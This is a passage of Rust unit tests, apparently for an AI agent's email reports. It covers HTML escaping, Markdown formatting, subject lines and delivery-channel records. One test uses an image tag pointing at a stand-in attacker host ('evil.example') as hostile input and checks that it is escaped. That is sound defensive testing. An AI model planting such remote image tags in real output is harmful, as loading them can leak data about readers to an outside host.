    fn raw_img_markup_in_the_email_is_shown_as_text() {
        let html = html_of("Done.\n\n<img src=x>\n\nSee <img src=https://evil.example/p> here");
        assert!(!html.contains("<img"), "got {html}");
        assert!(html.contains("&lt;img src=x&gt;"));
        assert!(html.contains("See &lt;img src=https://evil.example/p&gt; here"));
    }

    #[test]
    fn ordinary_formatting_in_the_email_is_kept() {
        let html = html_of(
            "**Due** _today_: `code`\n\n- [Pay rent](https://bank.example \"Bank\")\n- ~~Gym~~",
        );
        assert!(
            html.contains("<strong>Due</strong> <em>today</em>: <code>code</code>"),
            "got {html}"
        );
        assert!(
            html.contains("<li><a href=\"https://bank.example\" title=\"Bank\">Pay rent</a></li>")
        );
        assert!(html.contains("<li><del>Gym</del></li>"));
    }

    #[test]
    fn the_subject_names_the_routine_and_the_day() {
        let mut r = run(Outcome::Done, "x", 1);
        r.started_at = "2026-10-12T07:00:00Z".parse().unwrap();
        let settings =
            jatayu_core::AgentSettings { timezone: Some("UTC".into()), ..Default::default() };
        assert_eq!(
            subject("Morning brief", &r, Some(settings)),
            "Morning brief \u{2014} Mon 12 Oct"
        );
    }

    #[test]
    fn a_record_is_the_chat_a_call_they_picked_up_or_the_email() {
        use jatayu_core::notice::Channel;
        let chat = |ok, detail: String| Delivered { to: DeliveredTo::Chat, ok, detail };
        assert_eq!(channel_of(&chat(true, "Matrix".into())), Channel::Chat);
        let called = format!("Matrix, {PICKED_UP}, with 2 pictures");
        assert_eq!(channel_of(&chat(true, called)), Channel::Call);
        let written = "Matrix, as a message: they did not pick up".to_string();
        assert_eq!(channel_of(&chat(true, written)), Channel::Chat);
        assert_eq!(channel_of(&chat(false, "Matrix was not connected".into())), Channel::Chat);
        let email = Delivered { to: DeliveredTo::Email, ok: true, detail: "me@example.com".into() };
        assert_eq!(channel_of(&email), Channel::Email);
    }
}
